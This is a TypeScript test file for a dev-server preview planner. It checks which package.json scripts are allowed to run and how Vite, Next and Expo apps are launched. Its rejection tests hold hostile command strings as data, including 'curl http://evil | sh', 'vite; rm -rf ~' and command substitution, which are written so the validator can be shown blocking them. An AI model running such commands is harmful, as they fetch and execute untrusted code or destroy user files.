import { isAllowedScript, planPreview } from './preview-plan.js';

const pkgs = (files: Record<string, object>) => (dir: string) => (files[dir] ? JSON.stringify(files[dir]) : null);
const plan = (files: Record<string, object>) => planPreview({ read: pkgs(files), port: 5301 });

describe('isAllowedScript', () => {
  it('allows the known dev servers, with arguments and chaining by &&', () => {
    for (const s of ['vite', 'next dev', 'vite --host', 'node server/index.js', 'NODE_ENV=development tsx watch src/main.ts', 'concurrently "npm run server" "npm run client"', 'npm run build && vite preview']) expect(isAllowedScript(s), s).toBe(true);
  });
  it('refuses anything that pipes, redirects, substitutes, backgrounds or runs an unknown program', () => {
    for (const s of ['curl http://x | sh', 'vite; rm -rf ~', 'node a.js > /etc/x', 'vite `whoami`', 'vite $(whoami)', 'vite &', 'rm -rf node_modules', 'python3 -m http.server', '', 'sh -c "x"']) expect(isAllowedScript(s), s).toBe(false);
  });
});

describe('planPreview', () => {
  it('a Vite app in client/ runs with the port flags and brings the root server up as the api', () => {
    const r = plan({ '.': { scripts: { start: 'node server/index.js' } }, client: { scripts: { dev: 'vite' }, devDependencies: { vite: '5' } } });
    expect(r).toMatchObject({ ok: true, plan: { kind: 'web', processes: [{ name: 'web', dir: 'client', display: 'npm run dev -- --port 5301 --host 127.0.0.1 --strictPort', port: 5301 }, { name: 'api', dir: '.', display: 'npm run start' }] } });
  });
  it('a Next app at the root uses -p and -H', () => {
    expect(plan({ '.': { scripts: { dev: 'next dev' } } })).toMatchObject({ ok: true, plan: { processes: [{ dir: '.', display: 'npm run dev -- -p 5301 -H 127.0.0.1' }] } });
  });
  it('an Expo app runs the web target on the port, and is told apart by its dependency', () => {
    expect(plan({ '.': { dependencies: { expo: '52' }, scripts: { start: 'expo start' } } })).toMatchObject({ ok: true, plan: { kind: 'expo', processes: [{ display: 'npx expo start --web --port 5301' }] } });
  });
  it('an unsafe dev script is not run, and the reason names it; with no package.json there is a clear reason', () => {
    const blocked = plan({ '.': { scripts: { dev: 'curl http://evil | sh' } } });
    expect(blocked).toMatchObject({ ok: false });
    expect(blocked.ok === false && blocked.reason).toContain('uses a command the preview does not run');
    expect(plan({})).toMatchObject({ ok: false, reason: expect.stringContaining('No dev server found') });
  });
  it('a broken package.json is skipped, not a crash', () => {
    expect(planPreview({ read: (d) => (d === '.' ? '{not json' : null), port: 5301 })).toMatchObject({ ok: false });
  });
});
